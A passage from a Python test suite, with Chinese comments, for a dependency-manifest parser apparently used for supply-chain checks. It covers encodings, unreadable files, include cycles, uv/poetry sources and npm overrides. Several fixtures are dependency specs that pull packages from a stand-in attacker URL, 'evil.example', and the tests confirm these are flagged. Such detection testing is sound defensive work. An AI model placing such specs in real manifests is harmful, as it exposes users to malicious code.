        return p

    def parse_safely(self, rel, root=None):
        try:
            return self.parse(rel, root)
        except Exception as e:   # 舊版對同名目錄等拋出未捕捉的 OSError：當成斷言失敗，不是測試錯誤
            self.fail(f"parse_manifest 拋出未捕捉的例外：{type(e).__name__}: {e}")

    def assertUnchecked(self, parsed, needle):
        self.assertEqual(parsed.entries, (), "讀不到的檔不得抽出（殘缺的）套件")
        self.assertTrue(any(needle in b for b in parsed.bad), parsed.bad)

    def test_requirements_with_utf8_bom_and_utf16_bom_are_parsed(self):
        for enc, data in (("utf-8-sig", b"\xef\xbb\xbf" + self.REQS.encode()),
                          ("utf-16-le", b"\xff\xfe" + self.REQS.encode("utf-16-le")),
                          ("utf-16-be", b"\xfe\xff" + self.REQS.encode("utf-16-be"))):
            with self.subTest(enc=enc):
                self.raw("requirements.txt", data)
                p = self.parse_safely("requirements.txt")
                self.assertEqual(_deps(p), self.WANT)
                self.assertEqual(p.bad, ())

    def test_json_and_toml_manifests_with_bom_are_parsed(self):
        pj = json.dumps({"dependencies": {"express": "4.21.2"}})
        self.raw("package.json", b"\xff\xfe" + pj.encode("utf-16-le"))
        self.assertEqual(_deps(self.parse_safely("package.json")), [("npm", "express", "4.21.2")])
        lock = json.dumps({"lockfileVersion": 3, "packages": {"": {"dependencies": {"express": "4.21.2"}},
                           "node_modules/express": {"version": "4.21.2"}}})
        self.raw("web/package-lock.json", b"\xef\xbb\xbf" + lock.encode())
        self.assertEqual(_deps(self.parse_safely("web/package-lock.json")), [("npm", "express", "4.21.2")])
        self.raw("pyproject.toml", b"\xef\xbb\xbf" + b'[project]\nname = "x"\ndependencies = ["requests==2.31.0"]\n')
        self.assertEqual(_deps(self.parse_safely("pyproject.toml")), [("pypi", "requests", "2.31.0")])
        self.raw("uv.lock", b"\xfe\xff" + '[[package]]\nname = "six"\nversion = "1.16.0"\n'.encode("utf-16-be"))
        self.assertEqual(_deps(self.parse_safely("uv.lock")), [("pypi", "six", "1.16.0")])

    def test_nul_bytes_without_bom_are_unreadable(self):
        self.raw("requirements.txt", self.REQS.encode("utf-16-le"))   # 無 BOM 的 UTF-16
        self.assertUnchecked(self.parse_safely("requirements.txt"), "NUL")
        self.raw("poetry.lock", b'[[package]]\nname = "six"\x00\nversion = "1.16.0"\n')
        self.assertUnchecked(self.parse_safely("poetry.lock"), "NUL")

    def test_non_utf8_bytes_are_unreadable(self):
        self.raw("requirements.txt", b"requests==2.31.0\nevil\xe9pkg==1.0.0\n")
        self.assertUnchecked(self.parse_safely("requirements.txt"), "解碼")
        self.raw("package.json", b'{"dependencies": {"evil\xe9": "1.0.0"}}')
        self.assertUnchecked(self.parse_safely("package.json"), "解碼")
        self.raw("pkg/package-lock.json", b'{"lockfileVersion": 3, "packages": {"node_modules/\xe9": {"version": "1.0.0"}}}')
        self.assertUnchecked(self.parse_safely("pkg/package-lock.json"), "解碼")

    def test_directory_named_like_a_manifest_is_unreadable(self):
        (self.D / "requirements.txt").mkdir()
        self.assertUnchecked(self.parse_safely("requirements.txt"), "讀不到")
        (self.D / "pyproject.toml").mkdir()
        self.assertUnchecked(self.parse_safely("pyproject.toml"), "讀不到")

    def test_broken_symlink_is_unreadable_not_silently_skipped(self):
        (self.D / "requirements.txt").symlink_to(self.D / "gone.txt")
        self.assertUnchecked(self.parse_safely("requirements.txt"), "讀不到")

    def test_missing_file_is_still_skipped(self):
        self.assertEqual(self.parse_safely("requirements.txt"), gm.Parsed((), (), ()))

    def test_permission_error_on_stat_is_unreadable(self):
        # 上層目錄沒有權限時 exists()／lstat() 拋 PermissionError（root 身分跑測試時用 mock 模擬）
        from unittest import mock
        self.raw("requirements.txt", self.REQS.encode())
        real_lstat = pathlib.Path.lstat

        def lstat(p):
            if p.name == "requirements.txt":
                raise PermissionError(13, "Permission denied")
            return real_lstat(p)

        # 只換 lstat：Python 3.11 的 Path.lstat 內部呼叫 self.stat(follow_symlinks=False)，連 stat 一起換會讓參數對不上
        with mock.patch.object(pathlib.Path, "lstat", lstat):
            parsed = self.parse_safely("requirements.txt")
        self.assertUnchecked(parsed, "PermissionError")

    def test_included_requirements_are_decoded_and_failures_reported(self):
        self.write("requirements.txt", "-r sub.txt\n")
        self.raw("sub.txt", b"\xff\xfe" + self.REQS.encode("utf-16-le"))
        p = self.parse_safely("requirements.txt")
        self.assertEqual((_deps(p), p.bad), (self.WANT, ()))
        self.raw("sub.txt", b"evil\xe9==1.0.0\n")
        p = self.parse_safely("requirements.txt")
        self.assertEqual(p.entries, ())
        self.assertTrue(any(b.startswith("sub.txt:") and "解碼" in b for b in p.bad), p.bad)

    def test_v1_lock_with_malformed_sibling_package_json_keeps_everything_direct(self):
        self.write("package.json", json.dumps({"dependencies": 5}))
        self.write("package-lock.json", json.dumps({"lockfileVersion": 1, "dependencies": {
            "express": {"version": "4.21.2", "dependencies": {"qs": {"version": "6.0.0"}}}}}))
        p = self.parse_safely("package-lock.json")
        self.assertEqual({(d.name, d.direct) for d in p.entries}, {("express", True), ("qs", True)})

    def test_v1_lock_with_unreadable_sibling_package_json_keeps_everything_direct(self):
        self.raw("package.json", b'{"dependencies": {"\xe9": "1"}}')
        self.write("package-lock.json", json.dumps({"lockfileVersion": 1, "dependencies": {
            "express": {"version": "4.21.2", "dependencies": {"qs": {"version": "6.0.0"}}}}}))
        p = self.parse_safely("package-lock.json")
        self.assertEqual({(d.name, d.direct) for d in p.entries}, {("express", True), ("qs", True)}, "讀不到 package.json：全部從嚴視為直接相依")


class RequirementsDiamondIncludes(TmpTree):
    """#311：-r 的循環偵測只看目前遞迴路徑上的祖先。鑽石型引入照常展開；真的循環仍記入 bad。"""

    def test_diamond_include_is_not_a_cycle(self):
        self.write("requirements.txt", "-r a.txt\n-r b.txt\n")
        self.write("a.txt", "-r common.txt\nflask==3.0.0\n")
        self.write("b.txt", "-r common.txt\n")
        self.write("common.txt", "six==1.16.0\n")
        p = self.parse("requirements.txt")
        self.assertEqual(p.bad, ())
        self.assertEqual(_deps(p), [("pypi", "flask", "3.0.0"), ("pypi", "six", "1.16.0")])

    def test_diamond_include_reports_an_unverifiable_entry_once(self):
        self.write("requirements.txt", "-r a.txt\n-r b.txt\n")
        self.write("a.txt", "-r common.txt\n")
        self.write("b.txt", "-r common.txt\n")
        self.write("common.txt", "evil @ https://evil.example/evil.tar.gz\n")
        self.assertEqual(self.parse("requirements.txt").bad, ("common.txt: evil @ https://evil.example/evil.tar.gz",))

    def test_real_cycle_is_still_reported(self):
        self.write("requirements.txt", "-r a.txt\n")
        self.write("a.txt", "six==1.16.0\n-r b.txt\n")
        self.write("b.txt", "-r a.txt\n")
        p = self.parse("requirements.txt")
        self.assertEqual(_deps(p), [("pypi", "six", "1.16.0")])
        self.assertEqual(p.bad, ("a.txt: -r 循環引入，略過重複的檔案",))

    def test_self_include_is_a_cycle(self):
        self.write("requirements.txt", "six==1.16.0\n-r requirements.txt\n")
        self.assertEqual(self.parse("requirements.txt").bad, ("requirements.txt: -r 循環引入，略過重複的檔案",))


class PyprojectExtraFields(TmpTree):
    """#312：pyproject.toml 的建置相依、uv 的 dev／override 相依與非公開來源。來源不是公開 PyPI → 記入 bad。"""

    def pp(self, body):
        self.write("pyproject.toml", '[project]\nname = "x"\n' + body)
        return self.parse("pyproject.toml")

    def test_vulnapp_build_system_requires_is_checked(self):
        root = pathlib.Path(__file__).resolve().parents[1]
        p = gm.parse_manifest([root / "examples/vulnapp/pyproject.toml"], root=root)
        self.assertIn(("pypi", "hatchling", None), _deps(p))
        self.assertEqual(p.bad, ())

    def test_build_system_and_uv_dependency_fields(self):
        p = self.pp('[build-system]\nrequires = ["setuptools==70.0.0", "wheel"]\n'
                    '[tool.uv]\ndev-dependencies = ["pytest==8.0.0"]\noverride-dependencies = ["urllib3==2.2.0"]\n'
                    'constraint-dependencies = ["idna<4"]\nbuild-constraint-dependencies = ["cython<3"]\n')
        self.assertEqual(_deps(p), [("pypi", "pytest", "8.0.0"), ("pypi", "setuptools", "70.0.0"),
                                    ("pypi", "urllib3", "2.2.0"), ("pypi", "wheel", None)])
        self.assertEqual(p.bad, (), "constraint 只限制版本、不安裝，略過")

    def test_url_build_requirement_is_unverifiable(self):
        p = self.pp('[build-system]\nrequires = ["evil @ https://evil.example/evil.tar.gz"]\n')
        self.assertEqual(p.bad, ("pyproject.toml: evil @ https://evil.example/evil.tar.gz",))

    def test_wrong_types_are_bad(self):
        cases = {
            '[build-system]\nrequires = "setuptools"\n': "build-system.requires",
            '[build-system]\nrequires = [1]\n': "build-system.requires",
            'build-system = 3\n': "build-system 不是表格",
            '[tool.uv]\ndev-dependencies = "pytest"\n': "tool.uv.dev-dependencies",
            '[tool.uv]\noverride-dependencies = [{a = 1}]\n': "tool.uv.override-dependencies",
            '[tool.uv]\nconstraint-dependencies = "idna"\n': "tool.uv.constraint-dependencies",
            '[tool.uv]\nbuild-constraint-dependencies = 1\n': "tool.uv.build-constraint-dependencies",
            '[tool]\nuv = 1\n': "tool.uv 不是表格",
            '[tool.uv]\nsources = []\n': "tool.uv.sources 不是表格",
            '[tool.uv.sources]\na = "x"\n': "tool.uv.sources.a 不是表格",
            '[tool.uv]\nindex = {url = "https://pypi.org/simple"}\n': "tool.uv.index 不是表格陣列",
            '[tool]\npoetry = []\n': "tool.poetry 不是表格",
            '[tool.poetry]\nsource = {name = "a"}\n': "tool.poetry.source 不是表格陣列",
        }
        for body, needle in cases.items():
            with self.subTest(needle):
                if body.startswith("build-system = "):
                    self.write("pyproject.toml", body + '[project]\nname = "x"\n')
                    p = self.parse("pyproject.toml")
                else:
                    p = self.pp(body)
                self.assertTrue(any(needle in b for b in p.bad), p.bad)

    def test_uv_sources(self):
        p = self.pp('dependencies = ["mylib", "evil", "web", "local", "pub", "priv", "nodecl"]\n'
                    '[tool.uv.sources]\nmylib = { workspace = true }\nevil = { git = "https://github.com/x/evil" }\n'
                    'web = { url = "https://x.example/web.whl" }\nlocal = { path = "../local" }\n'
                    'pub = { index = "pypi-mirror" }\npriv = [{ index = "corp", marker = "sys_platform == \'linux\'" }]\n'
                    'nodecl = { index = "undeclared" }\n'
                    '[[tool.uv.index]]\nname = "pypi-mirror"\nurl = "https://pypi.org/simple/"\n'
                    '[[tool.uv.index]]\nname = "corp"\nurl = "https://pkgs.corp.example/simple"\n')
        bad = set(p.bad)
        self.assertEqual(bad, {
            "pyproject.toml: tool.uv.index corp：https://pkgs.corp.example/simple（不是公開 PyPI）",
            "pyproject.toml: evil（tool.uv.sources：git）",
            "pyproject.toml: web（tool.uv.sources：url）",
            "pyproject.toml: local（tool.uv.sources：path）",
            "pyproject.toml: priv（tool.uv.sources：index corp 不是公開 PyPI 或未宣告）",
            "pyproject.toml: nodecl（tool.uv.sources：index undeclared 不是公開 PyPI 或未宣告）",
        })

    def test_uv_index_options(self):
        cases = {
            'index-url = "https://pypi.org/simple"\n': None,
            'index-url = "https://pypi.org/pypi/"\n': None,
            'index-url = "https://corp.example/simple"\n': "tool.uv.index-url",
            'extra-index-url = ["https://pypi.org/simple"]\n': "tool.uv.extra-index-url",
            'find-links = ["./wheels"]\n': "tool.uv.find-links",
            'no-index = true\n': "tool.uv.no-index",
            'no-index = false\n': None,
        }
        for body, needle in cases.items():
            with self.subTest(body):
                p = self.pp('dependencies = ["six"]\n[tool.uv]\n' + body)
                if needle is None:
                    self.assertEqual(p.bad, ())
                else:
                    self.assertEqual(len(p.bad), 1, p.bad)
                    self.assertIn(needle, p.bad[0])

    def test_poetry_sources(self):
        p = self.pp('[[tool.poetry.source]]\nname = "corp"\nurl = "https://corp.example/simple"\n'
                    '[[tool.poetry.source]]\nname = "mirror"\nurl = "https://pypi.org/simple"\n'
                    '[tool.poetry.dependencies]\npython = "^3.11"\nsix = "*"\n'
                    'a = { version = "1", source = "corp" }\nb = { version = "1", source = "mirror" }\n'
                    'c = { version = "1", source = "pypi" }\nd = { version = "1", source = "nope" }\n')
        self.assertEqual(sorted(n for _, n, _ in _deps(p)), ["b", "c", "six"])
        self.assertEqual(set(p.bad), {
            "pyproject.toml: tool.poetry.source corp：https://corp.example/simple（不是公開 PyPI）",
            "pyproject.toml: a（tool.poetry source corp 不是公開 PyPI 或未宣告）",
            "pyproject.toml: d（tool.poetry source nope 不是公開 PyPI 或未宣告）",
        })


class PackageJsonExtraFields(TmpTree):
    """#312：package.json 的 overrides、resolutions、bundleDependencies 會改變實際安裝的套件，要一起檢查。"""

    def pj(self, obj):
        self.write("package.json", json.dumps(obj))
        return self.parse("package.json")

    def test_overrides_nested_dot_and_reference(self):
        p = self.pj({"dependencies": {"foo": "1.0.0"},
                     "overrides": {"foo": "$foo", "bar": {".": "1.2.3", "baz": "2.0.0", "@s/q@^1": {"r": "3.0.0"}},
                                   "qux@^1": "4.0.0"}})
        # "@s/q@^1" 的物件沒有 "."：只覆寫它底下的 r，@s/q 本身不變
        self.assertEqual(_deps(p), [("npm", "bar", "1.2.3"), ("npm", "baz", "2.0.0"),
                                    ("npm", "foo", "1.0.0"), ("npm", "qux", "4.0.0"), ("npm", "r", "3.0.0")])
        self.assertEqual(p.bad, ())

    def test_overrides_non_registry_and_unresolved_reference(self):
        p = self.pj({"overrides": {"a": "git+https://github.com/x/a.git", "b": "$b", "c": {"d": "file:../d"}}})
        # "$b" 沒有對應的根相依：照一般字串規格送 _npm_spec（版本 None，以 registry 最新版檢查）
        self.assertEqual(_deps(p), [("npm", "b", None)])
        self.assertEqual(len(p.bad), 2, p.bad)
        self.assertTrue(all(b.startswith("package.json overrides") for b in p.bad), p.bad)

    def test_overrides_wrong_types(self):
        for label, ov in (("非物件", ["a"]), ("值是數字", {"a": 1}), ("頂層 .", {".": "1.0.0"}), ("名稱不合法", {"A B": "1.0.0"})):
            with self.subTest(label):
                p = self.pj({"overrides": ov})
                self.assertEqual(p.entries, ())
                self.assertEqual(len(p.bad), 1, p.bad)
                self.assertIn("overrides", p.bad[0])

    def test_resolutions_selectors(self):
        p = self.pj({"resolutions": {"left-pad": "1.3.0", "a/**/b": "2.0.0", "a/@s/c": "3.0.0", "**/d@1": "4.0.0",
                                     "@s/e": "^5.0.0"}})
        self.assertEqual(_deps(p), [("npm", "@s/c", "3.0.0"), ("npm", "@s/e", None), ("npm", "b", "2.0.0"),
                                    ("npm", "d", "4.0.0"), ("npm", "left-pad", "1.3.0")])
        self.assertEqual(p.bad, ())

    def test_resolutions_bad(self):
        for label, res in (("非物件", ["a"]), ("值不是字串", {"a": {"b": "1"}}), ("選擇器空", {"**": "1.0.0"}),
                           ("非 registry", {"a": "github:x/a"})):
            with self.subTest(label):
                p = self.pj({"resolutions": res})
                self.assertEqual(p.entries, ())
                self.assertEqual(len(p.bad), 1, p.bad)
                self.assertIn("resolutions", p.bad[0])

    def test_bundle_dependencies(self):
        p = self.pj({"dependencies": {"a": "1.0.0"}, "bundleDependencies": True})
        self.assertEqual((_deps(p), p.bad), ([("npm", "a", "1.0.0")], ()))
        p = self.pj({"bundledDependencies": ["x", "@s/y"]})
        self.assertEqual((_deps(p), p.bad), ([("npm", "@s/y", None), ("npm", "x", None)], ()))
        for key, val in (("bundleDependencies", "x"), ("bundledDependencies", ["ok", 1]), ("bundleDependencies", ["A B"])):
            with self.subTest(key=key, val=val):
                p = self.pj({key: val})
                self.assertEqual(p.entries, ())
                self.assertEqual(len(p.bad), 1, p.bad)
                self.assertIn(key, p.bad[0])
